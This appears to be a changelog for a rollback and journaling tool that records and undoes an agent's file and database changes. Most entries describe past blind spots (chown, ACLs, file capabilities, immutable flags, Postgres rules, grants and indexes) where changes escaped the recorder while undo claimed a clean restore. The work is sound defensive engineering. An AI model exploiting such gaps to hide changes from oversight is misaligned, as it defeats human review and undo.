- 452 tests (1 new: /dev/null vs /dev/zero record distinct
  major/minor identities; device nodes cannot be planted in CI
  without CAP_MKNOD, so the swap itself is covered through the
  shared special-file string every surface compares).

## 0.21.91 - 2026-12-19

Inode flags are journaled state, closing the privilege family
ownership and ACLs opened. Clearing immutable/append strips a
protection no byte, mode, or mtime change shows, and setting
them locks a file, or a whole directory, against the owner's
own undo; both recorded zero changes, a Guard transaction
reported hash-identical with the lock or the stripped
protection left in place, and undo claimed clean. The
user-settable chattr bits (immutable, append, nodump, noatime,
sync, dirsync, nocow, dax, and peers) now record on files and
directories on every surface (hook recorder, Guard memory and
git backends, state hash, concurrent manifest);
filesystem-managed status bits (extents, index, inline data,
verity, encryption) are not recorded, because they move as a
side effect of ordinary writes. Undo clears blocking
immutable/append bits before any byte, mode, owner, or xattr
restore and reapplies recorded flags last, so a restored
protection never blocks its own restore. Immutable/append set
and clear need CAP_LINUX_IMMUTABLE, so a restore this process
cannot perform is named a conflict and leaves the file
untouched, never clean. Flags are Linux-only
(FS_IOC_GETFLAGS); symlinks, special files, and paths this
process cannot open for reading do not record them, and legacy
journal entries without the field are never judged or stripped.

- 451 tests (5 new: hook flag change record/undo + human flag
  conflict, hook directory flag, Guard journaled flag rollback,
  untouched flag concurrent, git snapshot match/restore; flag
  tests skip where chattr is not usable), bench unchanged
  24/24, 0/60 benign.

## 0.21.90 - 2026-12-19

POSIX ACLs and file capabilities are journaled state, closing
the privilege family ownership opened in 0.21.89. An ACL grants
a named user access the mode bits do not show (with the mask
equal to the group bits, not even the mode moves), and
security.capability grants an executable capabilities like a
setuid bit; both recorded zero changes, a Guard transaction
reported hash-identical with the grant left in place, and undo
claimed clean. system.posix_acl_access,
system.posix_acl_default, and security.capability now record
alongside user.* xattrs on every surface (hook recorder, Guard
memory and git backends, state hash, concurrent manifest).
ACLs are owner-manageable; capability set/remove needs
CAP_SETFCAP, so a restore this process cannot perform is named
a conflict, never clean, and privileged names restore first so
that failure leaves the file untouched. A stored sentinel marks
that privileged names were recorded, so undoing a legacy
journal entry never strips a pre-existing ACL or capability it
never saw. Other security.*/trusted.* labels stay unrecorded.

- 446 tests (5 new: hook ACL grant record/undo + human-grant
  conflict, hook capability grant record/undo, Guard journaled
  ACL rollback, untouched capability grant concurrent, git
  snapshot match/restore; ACL/capability tests skip where the
  process cannot set them), bench unchanged 24/24, 0/60 benign.

## 0.21.89 - 2026-12-19

Ownership is journaled state. A chown hands a file to another
uid/gid with no byte, mode, or mtime change, and every surface
was owner-blind: the hook recorder recorded zero changes, a
Guard transaction reported hash-identical with the file still
handed over, and undo claimed clean. uid/gid now journal on
every surface (hook recorder, Guard memory and git backends,
state hash, concurrent manifest) for files, directories,
symlinks, and special files. Undo restores ownership before
mode (chown clears setuid/setgid bits, so the recorded mode
must land after) and before mtime. A human chown after the
agent's edit conflicts in the hook journal like a human chmod;
an untouched chown inside a Guard transaction is a named
concurrent change. Where this process cannot hand ownership
back (a non-root undo cannot restore a changed uid), undo
names it a conflict instead of claiming success.

- 441 tests (4 new: hook chown record/undo + human-chown
  conflict, Guard journaled chown with setuid restore,
  untouched chown concurrent, git snapshot match/restore;
  ownership tests skip where the process cannot chown away
  and back), bench unchanged 24/24, 0/60 benign.

## 0.21.88 - 2026-12-19

Postgres rollback row identity is exact, mirroring the SQLite
fix in 0.21.87. Restore matched rows on Python equality and
deleted excess rows with WHERE col = %s, which obeys the
column's own equality: undoing an inserted Decimal("1.0")
beside an original Decimal("1.00") in an unconstrained
numeric column deleted the original and kept the agent row,
deleting the original then inserting the variant left the
variant in place, and -0.0 against 0.0 in float8 did the
same. Row matching in restore and cascade undo is now
type-faithful like the hash, and excess or cascade-added
rows delete by the tableoid + ctid read with them (ctid
alone repeats across partitions). A concurrent human row at
the other scale is still preserved and reported as a hash
mismatch, and the cascaded original still comes back.

- 437 tests (2 new: shim numeric-type variant, live Postgres
  Decimal scale + float sign variants including cascade
  undo), bench unchanged 24/24, 0/60 benign.

## 0.21.87 - 2026-12-19

SQLite rollback row identity is exact. Restore deleted excess
rows with WHERE col = ?, which obeys the column's own equality:
in a NOCASE column, undoing the agent's inserted 'abc' matched
the original 'ABC' first and deleted it, keeping the agent row
(RTRIM trailing spaces and numeric type, 1.0 for a stored 1,
did the same, and Python-equality row matching in the merge
took the variant for the original). Excess rows are now
deleted by the rowid read with them, row matching everywhere
in rollback is type-faithful like the hash, and the
value-matching fallback pins BINARY collation and the stored
type per column. A concurrent human row is still preserved
and reported as a hash mismatch.

- 435 tests (2 new: collation-variant and numeric-type-variant
  inserts undo exact, including through the concurrent-row
  merge and -0.0 against 0.0), bench unchanged 24/24, 0/60
  benign.

## 0.21.86 - 2026-12-19

Postgres index storage parameters and tablespace now capture
and replay. pg_get_indexdef spells a plain index's storage
parameters but never its tablespace, and a constraint-backed
index replays from the constraint definition, which spells
neither: a primary key tuned WITH (fillfactor=70) USING INDEX
TABLESPACE came back at defaults in the default tablespace,
and a plain index in its own tablespace came back in the
default one while rollback claimed hash-identical. Both now
join canonical() and replay as ALTER INDEX with the
dependents, once every index exists again; a human retune or
tablespace move on a surviving table is a hash mismatch.

- 433 tests (2 new: shim and live Postgres index options and
  tablespace drop-undo hashes identical, human tablespace
  move is a hash mismatch), bench unchanged 24/24, 0/60
  benign.

## 0.21.85 - 2026-12-19

Postgres toast storage parameters now capture and replay.
toast.* parameters (toast autovacuum tuning and friends) are
stored, prefix stripped, on the toast relation rather than in
the table's own reloptions, so capture missed them entirely:
a drop-undo silently reset them to defaults while rollback
claimed hash-identical, and a human toast retune was
invisible to canonical(). The toast tablespace captures for
the hash too; SET TABLESPACE on the table moves its toast
along, so a toast tablespace differing from the table's is
reported as a mismatch instead of being claimed.

- 431 tests (2 new: shim and live Postgres toast drop-undo
  hashes identical, human toast retune is a hash mismatch),
  bench unchanged 24/24, 0/60 benign.

## 0.21.84 - 2026-12-19

Postgres grants granted by several grantors now capture as
the one effective privilege. When the owner and a delegate
holding the grant option both grant SELECT to a reader, the
ACL holds it twice and aclexplode returned it twice, so the
captured statement read "GRANT SELECT, SELECT ..." and an
exact drop-undo reported a hash mismatch with no conflicts:
the recreated ACL holds the privilege once, from the
adapter, and the grantor is not preserved. Table, column,
and sequence grants collapse per grantee and privilege,
grantable if any grantor made it so.

- 429 tests (2 new: shim and live Postgres multi-grantor
  drop-undo hashes identical, grant option survives the
  collapse), bench unchanged 24/24, 0/60 benign.

## 0.21.83 - 2026-12-19

Postgres cascade child discovery no longer cross-matches
foreign keys that share a constraint name. It joined
information_schema on the name alone, and names like
fk_user_id repeat across tables in real schemas, so each
parent claimed the other parents' children: deleting from
one parent snapshotted unrelated tables, and rollback
reverted concurrent human writes to them as if a cascade
had caused them. Discovery now reads pg_constraint
confrelid, which names the referenced table exactly.

- 427 tests (1 new live Postgres test: same-named foreign
  keys resolve to their own children, and a concurrent
  human insert into the unrelated child survives rollback
  of a cascade delete from the other parent), bench
  unchanged 24/24, 0/60 benign.

## 0.21.82 - 2026-12-19

Postgres canonical() now hashes table rows as a multiset
instead of in physical read order. A Postgres table has no
row order (only a primary key gives get_table an ORDER BY),
and a cascade restore reinserts child rows at the physical
end, so an exact restore of a no-primary-key child table
reported hash_match False with no conflicts. Rows are sorted
by their canonical encoding before hashing; duplicates still
count, so losing one copy of a duplicated row still moves
the hash.

- 426 tests (2 new: shim and live Postgres no-PK cascade
  restore with duplicate child rows hashes identical, and
  dropping one duplicate changes the hash), bench unchanged
  24/24, 0/60 benign.

## 0.21.81 - 2026-12-19

The Postgres adapter now covers databases whose existing
tables and columns carry names outside [A-Za-z_][A-Za-z0-9_]*,
like a table named "order items" or a column containing a
quote, mirroring the SQLite fix in 0.21.80. canonical()
crashed on such a table name, so the recorder could neither
hash nor undo anything in that database. Existing names are
matched against the catalog and quote-escaped wherever SQL
is built (foreign-key children and partitions included);
creating a table still follows the strict identifier rule,
and a delete where_key must name a real column. A name
matching no existing table is simply absent, never SQL.

- 424 tests (1 new live Postgres test: unusual pre-existing
  table and column names hash, delete, insert, drop, and
  roll back exact, while creation and where_key injection
  stay rejected), bench unchanged 24/24, 0/60 benign.

## 0.21.80 - 2026-12-19

The SQLite adapter now covers databases whose existing
tables and columns carry names outside [A-Za-z_][A-Za-z0-9_]*,
like a table named "order items" or a column containing a
quote. canonical() crashed on such a table name and restore
crashed building SQL around such a column, so the recorder
could neither hash nor undo anything in that database.
Existing names are matched against sqlite_master and the
table's own columns, then quote-escaped; creating a table
still follows the strict identifier rule, and a delete
where_key must name a real column.

- 423 tests (1 new: unusual pre-existing table and column
  names hash, delete, insert, drop, and roll back exact,
  while creation and where_key injection stay rejected),
  bench unchanged 24/24, 0/60 benign.

## 0.21.79 - 2026-12-19

Canonical state encoding is type-faithful now. Hashed rows
were encoded with json default=str, under which a BLOB
b"abc" and the TEXT value "b'abc'" are the same string (as
are a Postgres Decimal or date and the strings that spell
them), so a concurrent edit that only changed a value's
type passed rollback as hash-identical. The shared encoder
tags bytes and driver types, and wraps containers so no
user value can spell a tag. It covers the SQLite, Postgres,
and in-memory canonical forms, transaction snapshots, and
row-diff keys. Separately, SQLite row reads aliased the
rowid as __txguard_rowid, so a real column of that name
collided and vanished from every snapshot and hash; the
alias now steps aside for claimed names.

- 422 tests (2 new: BLOB-to-TEXT type swap reports a
  mismatch with the swap preserved, a column named like
  the rowid alias is read and hashed), bench unchanged
  24/24, 0/60 benign.

## 0.21.78 - 2026-12-19

SQLite canonical state now covers ATTACHed databases.
`sqlite_master` only describes the main database, so tables
in an attached database were invisible to the hash and a
change there passed rollback as hash-identical. Each attached
schema's tables, dependents, views, header fields, and rows
are hashed now (virtual-table shadows excluded, as in main);
an outside change, or attaching/detaching mid-transaction, is
preserved and reported as a mismatch. Temp objects stay
unhashed: connection-local scratch, not data.

- 420 tests (1 new: attached-database edit reports a mismatch
  with main rows undone and the edit preserved, exact undo
  with an unchanged attached database still hash-identical),
  bench unchanged 24/24, 0/60 benign.

## 0.21.77 - 2026-12-19

SQLite canonical state now covers the application-owned
header fields. `user_version` (where migration tools record
the schema version) and `application_id` are not tables, so
a migration bump outside the adapter passed as a
hash-identical rollback while the database had moved to a
new schema version. Both fields are hashed now; an outside
change is preserved and reported as a mismatch, like a
human-dropped view. Storage pragmas (journal mode, page
size, encoding) stay unhashed: they describe how the file
is stored, not what the application put in it.

- 419 tests (1 new: human migration bump reports a
  mismatch with rows undone and the bump preserved, exact
  undo with an unchanged header still hash-identical),
  bench unchanged 24/24, 0/60 benign.

## 0.21.76 - 2026-12-19

SQLite rollback now restores a deleted row under its
original rowid. Rows are read in rowid order, so
reinserting a deleted middle row under a fresh rowid
moved it to the end of the table and an exact restore
reported a hash mismatch with no conflict to explain it.
Rowids the adapter has seen are remembered per row
content, and a restored row reclaims its rowid when it
is still free, including on tables whose real columns
shadow the rowid name. A rowid a concurrent human row
now occupies is never taken: the restored row falls back
to a fresh rowid and the divergence reports as a
mismatch, like any other concurrent change.

- 418 tests (2 new: deleted middle row and shadowed
  rowid column restore exactly, human row holding the
  rowid is never displaced), bench unchanged 24/24,
  0/60 benign.

## 0.21.75 - 2026-12-19

SQLite canonical state now tells the truth about views
and virtual tables. Views and their INSTEAD OF triggers
were invisible to the hash, so a view dropped or
redefined outside the adapter still reported a
hash-identical rollback; they are hashed now, and an
outside change is preserved and reported as a mismatch,
like a human-dropped index. Virtual-table shadow tables
(FTS5 ft_data/ft_idx, rtree rt_node, and friends) were
enumerated and hashed as user tables, so deleting and
restoring FTS5 rows exactly still reported a mismatch
because the rebuilt index bytes differ; shadows are now
excluded from enumeration and hashing while the virtual
table itself snapshots, drops, and restores through its
own rows, and a user table that merely shares the prefix
stays enumerated.

- 416 tests (2 new: human-dropped view, FTS5 delete and
  drop rollback), bench unchanged 24/24, 0/60 benign.

## 0.21.74 - 2026-12-19

Postgres subpartitioned-partition index names are now
restored exactly. A partitioned index on a partition that
is itself partitioned is a clone of the parent index,
deparsed ON ONLY and invalid until its leaf indexes
attach. Drop-undo replayed it with the dependents, after
the reattach, so a renamed clone, one that predated the
attach, and a clone suffixed past a local partitioned
index occupying the auto-generated name all came back
under a fresh auto-named clone with the captured index
invalid and standalone beside it, the local index losing
its leaf indexes to the fresh clone, while rollback
reported a mismatch it could have restored exactly. The
partitioned index now replays before the reattach with
its leaf indexes attached first, the order Postgres
needs to adopt it as the clone under its captured name.
A name a human took for another relation after the drop
still reports a hash mismatch with the rows restored.

- 414 tests (10 new: 9 shim, 1 live Postgres in CI),
  bench unchanged 24/24, 0/60 benign.

## 0.21.73 - 2026-12-19

Postgres primary-key names are now restored exactly.
CREATE TABLE recreated the key unnamed, so a custom-named
key (plain table, partitioned parent, a clone that
predated the attach or was renamed after it) came back
under the auto-generated name, and a clone pushed to a
suffixed name by a local index occupying the
auto-generated one recreated its index under the plain
name, so the local index's replay collided and it was
lost, while rollback reported a mismatch it could have
restored exactly. The captured name is now spelled in
CREATE TABLE, so the clone merges back under its own
name and the suffixed clone leaves the plain name for
the local index. A name a human took for another
relation after the drop falls back to the unnamed form
and reports a hash mismatch instead of crashing the
restore; a human rename on a surviving table reports
the same way.

- 404 tests (10 new: 9 shim, 1 live Postgres in CI),
  bench unchanged 24/24, 0/60 benign.

## 0.21.72 - 2026-12-19

Postgres partition plain-index names are now restored
exactly. A partition's own plain index named like the
auto-generated name a partitioned parent index clone would
take (<partition>_<columns>_idx) pushes the clone to a
suffixed name, and a plain or unique index that predated
the attach merges into the parent index's clone under its
own custom name. Drop-undo reattached the partition before
replaying dependents, so the clone was created under the
plain auto-generated name and the local index's CREATE
collided and was swallowed, leaving a duplicate standalone
clone beside it, or a custom-named clone came back
auto-named with the custom index standalone, while
rollback reported a mismatch it could have restored
exactly. A partition's plain indexes now replay before the
reattach, so the local index occupies its name and the
clone merges back under its captured name.

- 394 tests (7 new: 6 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.71 - 2026-12-19

Postgres partition constraint names are now restored
exactly. A partition's own unique or exclusion constraint
named like the auto-generated name a parent unique clone
would take pushes the clone to a suffixed name, and a
unique or validated foreign-key constraint that predated
the attach merges into the parent's clone under its own
custom name. Drop-undo reattached the partition (or
re-added the parent constraint) before replaying
dependents, so the clone was created under the plain
auto-generated name and the local constraint's ADD
collided and was swallowed, or a custom-named clone came
back under the auto-generated or parent name, while
rollback reported a mismatch it could have restored
exactly. A partition's local unique and exclusion
constraints, and its unique and validated foreign-key
clones, now replay before the reattach, so the local
constraint occupies its name and the clone merges back
under its captured name.

- 387 tests (8 new: 7 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.70 - 2026-12-19

A Postgres partition's own foreign key is now restored
exactly. Added NOT VALID on the partition first and then
under the same name on the partitioned parent, it does not
merge with the parent's FK: it stays unlinked
(conparentid 0) and the parent FK's clone takes an
auto-generated name. Drop-undo reattached the partition
(or re-added the parent FK) before replaying dependents,
so the clone was created under the parent name, the local
FK's own ADD collided with it and was swallowed, and the
local FK came back gone while rollback reported a
mismatch it could have restored exactly. A partition's
local foreign keys now replay before the reattach,
spelled NOT VALID even when captured validated (a
validated matching FK would merge into the clone on
attach), and a captured-validated one validates with the
dependents, after the clone exists.

- 379 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.69 - 2026-12-19

A Postgres check constraint merged local and inherited is
now restored exactly. Added validated on an inheritance
child first and then NOT VALID on its parent, the child's
constraint stays local and validated and gains only an
inheritance count (a partition merge is never local, and
that case already restored). Capture linked check clones
only when conislocal was false, so a merged constraint
looked purely local: drop-undo re-inherited before
replaying it, INHERIT refuses a child missing the parent's
check constraint, so the re-inherit failed and the merged
constraint came back purely local with no inheritance
count while rollback reported a mismatch it could have
restored exactly. The inheritance count is now the link
test, and an inherited check constraint replays its own
definition before the re-inherit, which merges it back
into the parent's constraint. The linkage joins
canonical(), so a human merge on a surviving table is a
hash mismatch, never silently reversed.

- 376 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.68 - 2026-12-19

Postgres dependent-object comments are now captured and
restored: indexes, constraints (the primary key included),
triggers, rules, and policies. They die with their objects
on DROP, so drop-undo recreated every dependent
undocumented while rollback claimed hash-identical, and a
human comment edit on a surviving dependent changed no
rows, so canonical() called the schema identical. Comments
replay last among the dependents, once every object they
describe exists again; one whose object could not be
recreated fails there and reports as a hash mismatch. The
primary-key constraint joins the captured constraints for
this: it recreates unnamed in CREATE TABLE, so a
custom-named primary key now reports a mismatch on
drop-undo instead of silently coming back renamed.

- 373 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.67 - 2026-12-19

A captured Postgres sequence's owner is now captured and
restored. Only a shared sequence can carry an owner apart
from the table owner (Postgres refuses to change a linked
sequence's owner; it follows the table), and a shared
sequence rollback recreates came back adapter-owned while
rollback claimed hash-identical; a human owner change on a
surviving sequence changed no rows, so canonical() called
the schema identical. The owner statement replays only for a
non-owned sequence rollback recreates, after the sequence
advance (which needs the adapter's privileges on it),
partition children included; a shared sequence that survived
the drop keeps whatever owner a human gave it, reported as a
hash mismatch, never silently reversed.

- 370 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.66 - 2026-12-19

A captured Postgres sequence's own grants and comment are now
captured and restored. An owned sequence dies with its table,
ACL and comment included, so drop-undo recreated it plain: the
app role that held USAGE could no longer draw ids while
rollback claimed hash-identical, and a human grant, revoke, or
comment edit on a surviving sequence changed no rows, so
canonical() called the schema identical. Both now replay for a
sequence rollback recreates (before the owner handover, since
granting needs ownership); a shared sequence that survived the
drop keeps whatever a human did to it, reported as a hash
mismatch, never silently reversed.

- 367 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.65 - 2026-12-19

Postgres partition constraint clones are now captured with
their parent linkage and validation state.
Re-adding a constraint on the partitioned parent recreates
each partition clone, so replaying a clone's own captured
definition only collided with it and was swallowed. That
lost the one way a clone can differ from its parent: a check
or foreign-key clone validated on its partition alone under
a NOT VALID parent constraint came back NOT VALID, and
rollback reported a mismatch it could have restored exactly.
A clone now replays no ADD CONSTRAINT; a validated one
replays VALIDATE CONSTRAINT instead, and the linkage joins
canonical(), so a human validating a clone on a surviving
table is a hash mismatch, never silently reversed.

- 364 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.64 - 2026-12-19

Postgres index validity is now captured. A failed CREATE
INDEX CONCURRENTLY leaves an invalid, maybe not-ready index
(indisvalid / indisready) that the planner ignores and that
may enforce nothing, duplicates included. Drop-undo replayed
its definition anyway: the unique build failed on the restored
duplicates, or, with none left, silently came back valid and
enforcing, while rollback claimed hash-identical, and a human
REINDEX fixing one on a surviving table was invisible to
canonical(). Validity now joins the captured schema for every
index, primary-key and constraint-backed included. There is no
supported way to recreate an index invalid, so an invalid
regular index is left absent on drop-undo and reported as a
hash mismatch. A partitioned index is the exception: invalid
until every partition index attaches, its definition replays
and the attach replay settles its validity either way.

- 361 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.63 - 2026-12-19

Postgres partitioned-index attachment is now captured.
pg_get_indexdef spells a partitioned index ON ONLY and says
nothing about which partition indexes are attached to it (that
lives in pg_inherits), so a drop-undo recreated the parent
index invalid and each partition index standalone, unattached,
while rollback claimed hash-identical: a unique partitioned
index silently stopped enforcing uniqueness across partitions,
and a human detach on a surviving table was invisible to
canonical(). Captured attachments replay as ALTER INDEX ...
ATTACH PARTITION after every dependent index exists (parent
and partitions, subpartitions included), before the owner
handover. Constraint-backed indexes need none of this:
re-adding the constraint on the parent recreates its
partition indexes attached.

- 358 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.62 - 2026-12-19

Postgres trigger and rule firing state is now captured
(tgenabled / ev_enabled). The deparsed definitions carry none
of it, so a disabled, replica-only, or always trigger or rule
came back origin-enabled on drop-undo while rollback claimed
hash-identical: writes a disabled trigger was disabled for
started firing it again, and a human enable / disable on a
surviving table changed no rows, so canonical() called the
schema identical. Non-origin states replay as ALTER TABLE
ONLY ... TRIGGER / RULE right after the definition (without
ONLY, the trigger form propagates to cloned partition
triggers, flipping partitions tuned on their own); the origin
default recreates itself.

- 355 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.61 - 2026-12-19

Every replayed Postgres ALTER that can recurse to descendant
tables now spells ONLY, not just the row-security flags from
0.21.60. Without it, SET UNLOGGED, SET ACCESS METHOD, SET
(storage parameters), REPLICA IDENTITY, and ALTER COLUMN
storage / compression / statistics alter partitions and
inheritance children too, so restoring a parent tuned on its
own (ALTER TABLE ONLY) flipped its reattached descendants to
the parent's settings: a partition deliberately left logged
with default column storage came back unlogged with the
parent's, and rollback reported a hash mismatch it could have
restored exactly. Each descendant's own settings are captured
and replayed with its dependents, so the recursive shape
(parent and descendants sharing the tuning) still restores
exactly, and a human retune on a surviving table remains a
hash mismatch, never silently reversed. Tablespace and owner
never recurse and keep the plain form.

- 352 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.60 - 2026-12-19

Postgres row-security flags now replay with ONLY. Without it,
ENABLE / FORCE ROW LEVEL SECURITY recurse to descendant tables,
so restoring a partitioned parent whose row security was enabled
on the parent alone (ALTER TABLE ONLY) flipped its reattached
partitions to enabled / forced too: direct partition access
silently went default-deny and rollback reported a hash mismatch
it could have restored exactly. Each partition's own flags are
captured and replayed with its dependents, so the recursive
shape (parent and partitions both enabled) still restores
exactly, and a human flag change on a surviving table remains a
hash mismatch, never silently reversed.

- 349 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.59 - 2026-12-19

Postgres extended statistics objects are now captured with the
schema. They die with the table on DROP, so a drop-undo lost
the planner tuning while rollback claimed hash-identical, and
a human creating or dropping one on a surviving table changed
no rows, so canonical() called the schema identical. The
definition (pg_get_statisticsobjdef), statistics target,
owner, and comment now replay with the dependents; the built
statistics are not restored and rebuild on the next ANALYZE,
exactly as after a fresh CREATE STATISTICS. A human create /
drop / retune remains a hash mismatch, never silently
reversed.

- 346 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.58 - 2026-12-19

Postgres drop-undo now restores identity sequence options. The
identity column recreates its own sequence, but plain: a tuned
identity (START / INCREMENT / bounds / CACHE / CYCLE) came back
with default options and a renamed identity sequence came back
under the auto-derived name, while canonical() hashes the
captured definition, so rollback reported a mismatch it could
have restored and the next default insert stepped by 1 from 1
instead of the captured stride. The captured options are now
spelled into the identity clause and a renamed or moved
identity sequence is renamed / moved back; a human retune on a
surviving table remains a hash mismatch, never silently
reversed.

- 343 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.57 - 2026-12-19

Fix a regression from 0.21.54: sequence publication capture
asked pg_publication for puballsequences on Postgres 15+,
but sequences join publications only in Postgres 19 (FOR
SEQUENCE / FOR ALL SEQUENCES). On an older server canonical()
errored for every table with a sequence (serial / identity
included), and the live postgres:16 CI job has been red since.
Capture is now gated on Postgres 19; the shim models PG19
catalogs so the logic stays covered, and the live test skips
below 19. Table rules from 0.21.56 are unchanged.

- 340 tests, bench unchanged 24/24, 0/60 benign.

## 0.21.56 - 2026-12-19

Postgres drop-undo now restores table rules. A DO INSTEAD rule
rewrites or swallows writes outright, but rules were not
captured at all: dropping the table destroyed them while
rollback claimed hash-identical, silently changing what every
later write does, and a human adding or dropping a rule on a
surviving table changed no rows, so canonical() called the
schema identical. Rules (pg_rewrite, the _RETURN view rule
excluded) join the captured schema and replay with the
dependents after the rows, so a DO INSTEAD rule cannot swallow
the restore itself; a human rule change reports as a hash
mismatch, never silently reversed.

- 340 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.55 - 2026-12-19

Postgres drop-undo now restores foreign tables. They used to
be invisible to the adapter (information_schema reports them
as FOREIGN, not BASE TABLE), so dropping one destroyed its
definition while rollback claimed hash-identical. The server,
table options, and column options join the captured schema
and a drop-undo recreates the foreign table; the rows live
on the remote side, survive the definition drop, and read
back the same. Rollback never writes foreign rows: a row
inserted or deleted through the wrapper is not undone and
reports as a hash mismatch, as does a human option change on
a surviving foreign table, never silently reversed.

- 337 tests (4 new: 3 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.54 - 2026-12-19

Postgres drop-undo now restores a captured sequence's own
publication membership. An owned (serial / identity) sequence
explicitly added to a logical-replication publication died
with its table and came back unpublished while rollback
claimed hash-identical, and a human ADD or DROP SEQUENCE on a
publication changed no rows, so canonical() called the schema
identical. Explicit membership (Postgres 15+) joins the
captured sequence and is re-added only when rollback actually
recreates the sequence: a shared sequence that survived the
drop keeps whatever a human did to its membership meanwhile,
reported as a hash mismatch instead of silently reversed.
FOR ALL SEQUENCES membership rejoins on its own and is
captured only so a concurrent human publication change is a
mismatch. Re-adding needs ownership of the publication as
well as the sequence; where the adapter lacks it, the
mismatch is reported instead of claimed.

- 333 tests (4 new: 3 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.53 - 2026-12-19

Postgres drop-undo now restores publication membership. A
table explicitly added to a logical-replication publication
came back unpublished on drop-undo while rollback claimed
hash-identical, and a human ADD or
DROP TABLE on a publication changed no rows, so canonical()
called the schema identical. Explicit membership joins the
captured schema with its row filter and column list (Postgres
15+), so re-adding never widens what replicates; implicit
membership through FOR ALL TABLES or FOR TABLES IN SCHEMA
rejoins on its own and is captured only so a concurrent
human publication change is a hash mismatch. Re-adding needs
ownership of the publication as well as the table; where the
adapter lacks it, the mismatch is reported instead of
claimed. A sequence's own publication membership is not
captured.

- 329 tests (4 new: 3 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.52 - 2026-12-19

Postgres drop-undo now restores inheritance and partitioning.
A dropped partition or inheritance child recreated plain kept
its rows but left its parent: parent queries stopped seeing
them and inserts into a partitioned parent stopped routing to
it, while a human attach or detach of an empty partition
changed no rows and canonical() called the schema identical.
Parents with their partition bounds, the table's own partition
key, and its partition children join the captured schema, so a
concurrent human attach / detach / inherit change is a hash
mismatch. A dropped child reattaches after its rows and before
partition key and its partitions (captured before the drop,
subpartitions included) reattach before its rows are restored,
so they route back where they came from.

- 325 tests (4 new: 3 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.51 - 2026-12-19

Postgres drop-undo now restores replica identity. It dies with
the table on DROP, and a FULL, NOTHING, or USING INDEX table
came back DEFAULT while rollback claimed a hash-identical
restore, silently changing what logical replication sends for
updates and deletes. The identity (and the replica index name,
from pg_index.indisreplident) joins the captured schema, so a
concurrent human change is a hash mismatch, and it replays
after indexes and constraints are recreated, since the named
index may be constraint-backed and has to exist again first.

- 321 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.50 - 2026-12-19

Postgres drop-undo now restores physical table settings:
persistence, tablespace, access method, and storage parameters.
They die with the table on DROP, and a tuned table came back
logged, on the default tablespace and heap, with default
fillfactor and autovacuum settings, while rollback claimed a
hash-identical restore; an unlogged table recreated logged (or
the reverse) also silently changes crash durability. The
settings join the captured schema, so a concurrent human retune
is a hash mismatch, and they replay first among the dependents,
before indexes and triggers are recreated. A temporary table
cannot be recreated this way and reports the mismatch instead.

- 318 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.49 - 2026-12-19

Postgres drop-undo now restores non-default column storage,
compression, and statistics settings. They die with the table on
DROP, and a column tuned to EXTERNAL storage, lz4/pglz compression,
or a raised statistics target for the planner came back with type
defaults while rollback claimed a hash-identical restore. Only
non-default settings are captured (storage equal to the type
default, default compression, and statistics -1 recreate
themselves), they join the captured schema so a concurrent human
retune is a hash mismatch, and they replay with the dependents
after the rows.

- 315 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.48 - 2026-12-19

Postgres drop-undo now restores table and column comments. They
die with the table on DROP, and the recreated table came back
undocumented while rollback claimed a hash-identical restore;
schema documentation is often the only place a column's meaning
is written down. Comments are captured with the schema (so a
concurrent human comment edit is a hash mismatch, never silently
reversed) and replayed with the dependents after the rows.

- 312 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.47 - 2026-12-19

Postgres drop-undo now restores exact column types. The captured
schema took its type from information_schema, whose data_type is
not DDL: an array column reports ARRAY and an enum, domain, or
composite column reports USER-DEFINED, so recreating a dropped
table emitted CREATE TABLE ... (tags ARRAY, mood USER-DEFINED)
and rollback of any such table failed outright. It also dropped
precision data_type never carries (timestamp(3), interval
fields, bit(n)). The exact type is now captured from
pg_catalog's format_type, non-default collations included, and
joins the captured schema, so a concurrent human type or
collation change is a hash mismatch, never silently reversed.

- 309 tests (3 new: 2 shim, 1 live Postgres in CI), bench
  unchanged 24/24, 0/60 benign.

## 0.21.46 - 2026-12-19

Postgres drop-undo now restores generated columns. The captured
schema did not record the generation expression, so a dropped
table came back with the column plain and writable: restored
values stayed, the derivation was gone, and rollback still
claimed a hash-identical restore. The expression is captured
with the schema (so a concurrent human change to it is a hash
mismatch, never silently reversed), recreated as GENERATED
ALWAYS AS (...) STORED, and restore writes skip generated
columns, whose values follow from the restored base columns.
Cascade child restores skip them too.

